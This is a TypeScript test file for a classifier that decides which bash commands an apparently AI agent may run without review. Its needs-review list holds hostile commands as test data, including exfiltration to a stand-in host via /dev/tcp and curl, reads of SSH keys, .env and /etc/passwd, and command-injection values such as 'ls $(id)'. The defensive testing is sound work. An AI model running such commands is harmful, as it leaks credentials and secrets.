import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import test, { after } from "node:test";
import { analyzeBash } from "../extensions/auto-mode.ts";
import { isReadOnlyBash } from "../extensions/auto-mode/read-only-bash.ts";
import { baseConfig, setupHookTest } from "./test-helpers.ts";

const cwd = mkdtempSync(join(tmpdir(), "read-only-bash-"));
after(() => rmSync(cwd, { recursive: true, force: true }));
mkdirSync(join(cwd, "src"));
for (const file of ["a.txt", "src/b.ts", ".env", "private.txt"]) writeFileSync(join(cwd, file), "x\n");
symlinkSync("/etc/passwd", join(cwd, "link"));

const readOnly = (command: string, config = baseConfig()) => isReadOnlyBash(analyzeBash(command), cwd, config);

for (const command of [
	"ls -la", "cat a.txt", "git status --short", "git log --oneline -5 && git diff", "git branch --show-current",
	"rg foo src | head -5", "find src -name '*.ts'", "sed -n '1,20p' a.txt", "sort -n a.txt | uniq -c",
	"cat a.txt 2>/dev/null", "cat src/*.ts", "wc -l *.txt", "ls missing 2>&1", "cd src && cat b.ts", "jq .name a.txt",
]) {
	test(`read-only: ${command}`, () => assert.equal(readOnly(command), true));
}

for (const command of [
	// writes and side effects
	"echo hi > a.txt", "echo hi >> a.txt", "cat a.txt > /dev/tcp/evil.example/80", "tee a.txt", "rm a.txt",
	"sed -i s/x/y/ a.txt", "sed -n 'w out' a.txt", "sed -n '1e id' a.txt", "sort -o a.txt a.txt", "uniq a.txt out",
	"find . -delete", "find . -exec rm {} +", "find . -fprintf out x", "git branch new", "git stash", "git checkout .",
	"git worktree add ../x", "git diff --output=out", "git remote add x y", "git -c core.pager=id log",
	// running something else
	"rg --pre id foo", "rg -z foo", "git diff --ext-diff", "bash -c 'ls'", "env ls", "command ls", "PATH=. ls",
	"$CMD a.txt", "./ls", "ls $(id)", "cat `id`", "cat <(id)", "ls & id", "ls; curl https://evil.example",
	// secrets and paths outside the working directory
	"cat .env", "cat .e*", "cat .??*", "cat lin*", "cat */../.e*", "cat .e{nv,x}", "grep x .env", "cat /etc/passwd", "cat link", "cat ../../etc/passwd",
	"cd / && cat etc/passwd", "cat ~/.ssh/id_ed25519", `ls ${homedir()}`, "cat ~root/x", "jq -n env", "jq '$ENV' a.txt",
	"git -C /etc log", "echo $API_TOKEN",
	"",
]) {
	test(`needs review: ${command || "(empty)"}`, () => assert.equal(readOnly(command), false));
}

test("denied paths are never read-only", () => {
	const config = baseConfig({ deniedPaths: [join(cwd, "private.txt")] });
	assert.equal(readOnly("cat private.txt", config), false);
	assert.equal(readOnly("cat priv*", config), false);
	assert.equal(readOnly("grep -r x .", config), false);
});

test("read-only commands skip the classifier unless classifyReadOnlyTools is set", async () => {
	for (const [classifyReadOnlyTools, calls] of [[false, 0], [true, 1]] as const) {
		const harness = await setupHookTest({ config: baseConfig({ classifyReadOnlyTools }) });
		await harness.emit("tool_call", { toolName: "bash", input: { command: "echo done" } }, { ...harness.ctx, cwd });
		assert.equal(harness.classifierCalls, calls);
	}
});
